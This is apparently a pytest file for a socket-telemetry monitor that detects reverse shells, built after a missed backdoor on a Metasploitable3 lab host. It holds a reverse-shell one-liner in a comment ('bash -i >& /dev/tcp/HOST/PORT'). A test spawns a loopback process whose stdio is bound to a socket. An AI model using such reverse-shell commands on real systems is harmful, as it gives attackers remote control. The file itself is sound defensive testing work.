"""Socket telemetry on Metasploitable3 (Ubuntu 14.04, iproute2-ss131122).

14/12: a web RCE started `python3 /tmp/uploads/backdoor.py` (PID 3380) whose fds 0-3 were socket:[56749], and a
bash under it. The Agent reported no socket at all: `ss -H -O` is "invalid option" on that ss, and the psutil
fallback carried no inode, so no socket could be tied to a process.
"""
import socket
import subprocess
import sys
import time

import network_monitor
import socket_telemetry as telemetry
from connection_tracker import ConnectionTracker
from network_sources import CollectionError

# Verbatim from the victim (`ss -4 -tunapei`), plus the reverse shell line in the same format.
LEGACY = (
    "Netid  State      Recv-Q Send-Q     Local Address:Port       Peer Address:Port \n"
    'tcp    UNCONN     0      0                      *:68                    *:*      users:(("dhclient",1170,6)) ino:9051 sk:ffff8800ad82ea80 <->\n'
    "\t\n"
    'tcp    UNCONN     0      0                      *:111                   *:*      users:(("rpcbind",782,6)) ino:9404 sk:ffff8800ad67a380 <->\n'
    "\t\n"
    'tcp    ESTAB      0      0          192.168.0.135:51544         192.168.0.128:4444   '
    'users:(("bash",3381,2),("bash",3381,1),("bash",3381,0),("python3",3380,3),("python3",3380,0)) '
    "ino:56749 sk:ffff8800ad82f100 <->\n"
    "\t cubic wscale:7,7 rto:204 rtt:0.5/0.25\n"
)


def test_legacy_ss_lines_keep_owners_and_inode():
    rows = network_monitor.parse_ss(LEGACY, "IPv4")
    assert [r["src_port"] for r in rows] == [68, 111, 51544]          # header and continuation lines skipped
    shell = rows[-1]
    assert (shell["status"], shell["dst_ip"], shell["dst_port"], shell["inode"]) == ("ESTAB", "192.168.0.128", 4444, "56749")
    assert ("3381", "0") in shell["owners"] and ("3380", "3") in shell["owners"]


def test_modern_ss_owner_format_still_parses():
    line = 'tcp ESTAB 0 0 10.0.0.5:22 10.0.0.9:50000 users:(("sshd",pid=812,fd=3)) ino:4242 sk:1 <->'
    assert network_monitor.parse_ss(line, "IPv4")[0]["owners"] == [("812", "3")]


def test_old_ss_falls_back_to_the_legacy_command(monkeypatch):
    calls = []

    def run(name, *args, **_):
        calls.append(args)
        if "-H" in args:
            raise CollectionError("ss: invalid option -- 'H'")
        return LEGACY if args[0] == "-4" else ""

    monkeypatch.setattr(network_monitor, "run", run)
    errors = {}
    rows = network_monitor.socket_rows(errors)
    assert errors == {} and rows[-1]["inode"] == "56749"
    assert ("-4", "-tunapei") in calls


def test_successful_header_only_ss_retries_legacy(monkeypatch):
    def run(name, *args):
        return LEGACY if "-H" not in args and "-4" in args else LEGACY.splitlines()[0]

    monkeypatch.setattr(network_monitor, "run", run)
    errors = {}
    rows = network_monitor.socket_rows(errors)
    assert not errors and rows[-1]["inode"] == "56749"


def test_unparseable_ss_uses_psutil_and_reports_partial(monkeypatch):
    monkeypatch.setattr(network_monitor, "run", lambda *args: "usage: ss")
    monkeypatch.setattr(network_monitor, "_psutil_sockets", lambda: [])
    activity = {}
    assert telemetry.collect_connections(ConnectionTracker(), activity) == []
    assert activity["complete"] is False


def test_partial_table_recovers_peer_without_inventing_owner(monkeypatch):
    local, _, peer = network_monitor.parse_ss(LEGACY, "IPv4")
    monkeypatch.setattr(telemetry, "socket_rows", lambda errors: [local])
    monkeypatch.setattr(telemetry, "_psutil_sockets", lambda: [dict(peer, owners=[], inode=None)])
    activity = {}
    event, = telemetry.collect_connections(ConnectionTracker(), activity)
    assert event["dst_ip"] == peer["dst_ip"] and event["pid"] is None
    assert not event["is_suspicious"] and not activity["complete"]


def test_psutil_fallback_ties_a_reverse_shell_socket_to_its_process(monkeypatch):
    """No usable ss at all: the psutil rows now carry the inode, so stdio-on-socket is still verified."""
    monkeypatch.setattr(network_monitor, "run", lambda *a, **k: (_ for _ in ()).throw(CollectionError("ss: unavailable")))
    with socket.socket() as listener:
        listener.bind(("127.0.0.1", 0))
        listener.listen()
        # A shell whose stdin/stdout/stderr are a TCP socket, like `bash -i >& /dev/tcp/HOST/PORT 0>&1`.
        code = ("import os,socket,sys,time; s=socket.create_connection(('127.0.0.1',%d)); "
                "[os.dup2(s.fileno(),fd) for fd in (0,1,2)]; time.sleep(30)") % listener.getsockname()[1]
        child = subprocess.Popen([sys.executable, "-c", code], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL)
        try:
            peer, _ = listener.accept()
            with peer:
                time.sleep(0.2)
                started = time.time()
                errors = {}
                rows = [r for r in network_monitor.socket_rows(errors)
                        if any(int(pid) == child.pid for pid, _ in r["owners"])]
                assert "ss" in errors and rows and rows[0]["inode"]
                holders, attribution = telemetry.socket_holders(rows[0], started)
                assert attribution == "inode_verified" and holders[0]["pid"] == child.pid
                assert holders[0]["socket_stdio"] is True
        finally:
            child.kill()
            child.wait()
